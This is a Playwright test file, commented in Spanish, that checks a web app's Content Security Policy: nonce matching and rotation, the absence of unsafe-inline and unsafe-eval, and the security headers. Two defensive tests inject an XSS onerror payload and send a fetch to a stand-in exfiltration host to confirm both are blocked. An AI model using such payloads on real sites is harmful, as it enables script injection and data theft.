/**
 * La política de contenido, contra un navegador que la hace cumplir.
 *
 * Esto es lo que la Fase 8 verificó a mano y quedó anotado como deuda. Importa tenerlo
 * automatizado porque el modo de fallo es silencioso en las dos direcciones: si el nonce
 * de la cabecera deja de coincidir con el de los scripts, `strict-dynamic` no ejecuta
 * ninguno y la aplicación entera se queda en blanco **solo en producción**; y si alguien
 * relaja la política para arreglarlo, todo sigue funcionando y lo único que cambia es que
 * ya no protege.
 */

import { expect, test, type Page } from "@playwright/test";

import { CUENTA, esperarAviso, htmlDe } from "./ayudas";

/** Las violaciones de la política que el navegador denuncia mientras se pinta la página. */
function vigilarViolaciones(page: Page): string[] {
  const violaciones: string[] = [];
  page.on("console", (mensaje) => {
    if (mensaje.text().includes("Content Security Policy")) violaciones.push(mensaje.text());
  });
  return violaciones;
}

const NONCE = /'nonce-([^']+)'/;

test("la aplicación se pinta y sus scripts se ejecutan bajo la política", async ({ page }) => {
  const violaciones = vigilarViolaciones(page);

  await page.goto("/entrar");

  // Que se vea el formulario prueba el render del servidor. Que enviarlo devuelva el
  // mensaje del backend prueba lo demás: React ha hidratado —y para hidratar tienen que
  // haberse ejecutado los scripts de Next, con su nonce— y la llamada a la Server Action
  // ha salido y ha vuelto sin que `connect-src` la corte. Es la comprobación que
  // distingue "la CSP está puesta" de "la CSP funciona".
  await expect(page.getByRole("heading", { name: "Bienvenido" })).toBeVisible();
  await page.getByLabel("Correo o usuario").fill(CUENTA.identificador);
  await page.getByLabel("Contraseña").fill("la-que-no-es");
  await page.getByRole("button", { name: "iniciar sesión", exact: true }).click();
  await esperarAviso(page, "Credenciales incorrectas");

  expect(violaciones).toEqual([]);
});

test("el nonce de la cabecera es el que llevan los scripts de la página", async ({ page }) => {
  const { html, csp } = await htmlDe(page, "/entrar");
  const nonce = csp.match(NONCE)?.[1];

  expect(nonce).toBeTruthy();

  const enLosScripts = [...html.matchAll(/<script[^>]*\snonce="([^"]+)"/g)].map((m) => m[1]);
  expect(enLosScripts.length).toBeGreaterThan(0);
  // Un solo script con otro nonce es un script que el navegador no ejecuta.
  expect(new Set(enLosScripts)).toEqual(new Set([nonce]));
});

test("no queda ningún script sin nonce", async ({ page }) => {
  const { html } = await htmlDe(page, "/entrar");

  const sinNonce = [...html.matchAll(/<script(?![^>]*\snonce=)[^>]*>/g)].map((m) => m[0]);

  expect(sinNonce).toEqual([]);
});

test("el nonce cambia en cada navegación", async ({ page }) => {
  const primero = (await htmlDe(page, "/entrar")).csp.match(NONCE)![1];
  const segundo = (await htmlDe(page, "/crear-cuenta")).csp.match(NONCE)![1];

  // Un nonce fijo es un nonce que un atacante ya ha visto en el HTML de la página
  // anterior, y entonces no es un secreto.
  expect(primero).not.toEqual(segundo);
});

test("la política es la de producción, no la relajada de desarrollo", async ({ page }) => {
  const { csp } = await htmlDe(page, "/entrar");

  expect(csp).toContain("'strict-dynamic'");
  expect(csp).toContain("upgrade-insecure-requests");
  // `unsafe-eval` solo lo necesita el refresco en caliente del desarrollo.
  expect(csp).not.toContain("'unsafe-eval'");
  expect(csp).toMatch(/script-src (?![^;]*'unsafe-inline')/);
});

test("la política se cierra al origen de media declarado", async ({ page }) => {
  const { csp } = await htmlDe(page, "/entrar");

  expect(csp).toContain("https://media.ejemplo.test");
  // Y no queda el comodín de reserva, que es el valor cuando la variable está sin poner.
  // El `https:` suelto se distingue del origen concreto por lo que viene detrás.
  expect(csp).not.toMatch(/\shttps:(\s|;|$)/);
});

test("no ejecuta un manejador inyectado en el HTML", async ({ page }) => {
  await page.goto("/entrar");

  const ejecutado = await page.evaluate(async () => {
    const contenedor = document.createElement("div");
    // Es lo que pasaría si algún día entrara HTML ajeno por un nombre de usuario o un
    // mensaje del tablón y llegara al DOM sin escapar. `script-src` sin `unsafe-inline`
    // es lo que impide que el manejador corra.
    contenedor.innerHTML = `<img src="x" onerror="window.__inyectado = true">`;
    document.body.appendChild(contenedor);
    await new Promise((listo) => setTimeout(listo, 200));
    return (window as unknown as { __inyectado?: boolean }).__inyectado ?? false;
  });

  expect(ejecutado).toBe(false);
});

test("no deja pedir nada a un servidor que no sea la API", async ({ page }) => {
  await page.goto("/entrar");

  const salida = await page.evaluate(async () => {
    // `connect-src` es la directiva que convierte un XSS en un incordio en vez de en una
    // fuga: el script inyectado no tiene a dónde mandar lo que robe.
    try {
      await fetch("https://exfiltracion.ejemplo.test/roba", { mode: "no-cors" });
      return "permitido";
    } catch {
      return "bloqueado";
    }
  });

  expect(salida).toEqual("bloqueado");
});

test("las cabeceras fijas acompañan a la política", async ({ page }) => {
  const respuesta = await page.goto("/entrar");
  const cabeceras = respuesta!.headers();

  expect(cabeceras["x-content-type-options"]).toEqual("nosniff");
  expect(cabeceras["x-frame-options"]).toEqual("DENY");
  // Las URLs de Kaizu llevan códigos de invitación y de restablecimiento: no se manda la
  // ruta completa a un tercero al salir de aquí.
  expect(cabeceras["referrer-policy"]).toEqual("strict-origin-when-cross-origin");
  expect(cabeceras["permissions-policy"]).toContain("camera=(self)");
  expect(cabeceras["permissions-policy"]).toContain("geolocation=()");
});

test("las cabeceras fijas llegan también a lo que el proxy no toca", async ({ request }) => {
  // El service worker y el manifiesto están fuera del matcher del proxy a propósito: el
  // navegador los pide sin cookies. Las cabeceras de `next.config.ts` sí les llegan.
  const respuesta = await request.get("/manifest.webmanifest");

  expect(respuesta.headers()["x-content-type-options"]).toEqual("nosniff");
});
